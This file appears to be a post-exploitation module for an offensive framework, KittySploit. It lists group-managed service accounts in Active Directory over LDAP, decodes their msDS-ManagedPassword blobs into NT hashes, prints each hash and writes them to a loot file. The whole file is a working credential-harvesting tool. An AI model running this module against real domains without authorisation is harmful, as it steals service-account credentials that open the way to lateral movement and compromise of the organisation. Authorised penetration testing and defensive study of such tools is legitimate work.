#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Read gMSA managed passwords via msDS-ManagedPassword (ldap3)."""

from __future__ import annotations

import json

from kittysploit import *
from lib.protocols.ldap.gmsa import GmsaPasswordDecoder
from lib.protocols.ldap.ldap_post_client import LdapPostClient


class Module(Post, LdapPostClient):
    __info__ = {
        "name": "LDAP gMSA Password Gather",
        "description": (
            "List group-managed service accounts and decode msDS-ManagedPassword "
            "when the bind token may read the attribute."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.LDAP,
        "tags": ["ad", "ldap", "gmsa", "credentials"],
        "agent": {
            "risk": "intrusive",
            "approval_required": True,
            "produces": ["credentials"],
        },
    }

    max_accounts = OptInteger(50, "Maximum gMSA objects", False)
    save_loot = OptBool(True, "Write hash lines to output/loot/", False)

    def run(self):
        self.get_ldap_connection()
        decoder = GmsaPasswordDecoder()
        rows = self.search(
            "(objectClass=msDS-GroupManagedServiceAccount)",
            ["sAMAccountName", "dNSHostName", "msDS-ManagedPassword", "servicePrincipalName"],
            size_limit=int(self.max_accounts or 50),
        )

        findings = []
        print_info("=" * 80)
        for entry in rows:
            sam = self.attr_str(entry, "sAMAccountName")
            raw_list = self.attr_list(entry, "msDS-ManagedPassword")
            if not raw_list:
                print_info(f"  {sam}: msDS-ManagedPassword not readable")
                continue
            blob = raw_list[0]
            if not isinstance(blob, (bytes, bytearray)):
                blob = bytes(blob)
            decoded = decoder.decode_managed_password(blob)
            findings.append({"account": sam, **decoded})
            nt = decoded.get("nt_hash_current")
            if nt:
                print_success(f"  {sam} NT={nt}")
            elif decoded.get("error"):
                print_warning(f"  {sam}: {decoded.get('error')}")
            else:
                print_info(f"  {sam}: blob decoded without NT hash")

        if self.save_loot and findings:
            relpath = "loot/gmsa_passwords.json"
            safe = [{k: v for k, v in f.items() if k != "password"} for f in findings]
            if self.write_out_dir(relpath, json.dumps(safe, indent=2), quiet=True):
                print_success(f"Exported to {self.output_dir_path(relpath)}")

        return self.module_result(success=True, data={"gmsa": findings})